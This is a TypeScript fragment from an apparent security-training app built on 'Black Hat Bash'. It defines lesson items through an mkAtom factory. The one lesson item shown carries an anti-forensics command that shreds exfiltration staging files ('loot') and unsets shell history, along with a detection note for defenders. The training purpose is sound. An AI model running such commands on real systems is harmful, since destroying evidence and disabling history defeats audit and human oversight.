  mkAtom({ id: "a13-cleanup", lessonId: "A13", skillNodeId: "sn-bash-exfil", kind: "technique", title: "Secure delete + history clear", chapter: 13, listingRef: "Ch.13", exact: "shred -u chunk_* loot.enc loot.tgz; unset HISTFILE", explainer: "Securely remove the staging files and stop the session recording to frustrate disk forensics.", difficulty: "advanced", state: "locked", xp: 60, srs: true, mitigation: "Flag shred and history-clearing; append-only off-host audit preserves the trail the attacker erases.", ethics: true, tierUnlock: true }),
];

type MkAtomArgs = {
  id: string; lessonId: string; skillNodeId: string; kind: Atom["kind"]; title: string;
  chapter: number; listingRef?: string; exact: string; explainer: string;
  difficulty: Atom["difficulty"]; state: Atom["state"]; xp: number; srs: boolean;
  mitigation?: string; ethics?: boolean; tierUnlock?: boolean; oracle?: Atom["oracleSpec"]; triple?: Atom["triple"];
};

function mkAtom(a: MkAtomArgs): Atom {
  const offensive = a.kind === "technique" || a.kind === "toolInvocation" || a.kind === "codeListing";
  return {
    id: a.id,
    lessonId: a.lessonId,
    skillNodeId: a.skillNodeId,
    kind: a.kind,
    title: a.title,
    sourceCitation: { bookSlug: "black-hat-bash", chapter: a.chapter, listingRef: a.listingRef },
    exactArtifact: a.exact,
    oracleSpec: a.oracle ?? null,
    explainer: a.explainer,
    mitigationNote: a.mitigation ?? (offensive ? "Carries a required detection/mitigation note in the Defend beat." : undefined),
    ethicsGateFlag: a.ethics ?? false,
    tierUnlockFlag: a.tierUnlock ?? false,
    toolVerbatim: true,
    gradeOnly: a.oracle ? "deterministic" : "rubric_only",
    srsEligible: a.srs,
    difficulty: a.difficulty,
    state: a.state,
    xp: a.xp,
    triple: a.triple,
  };
}
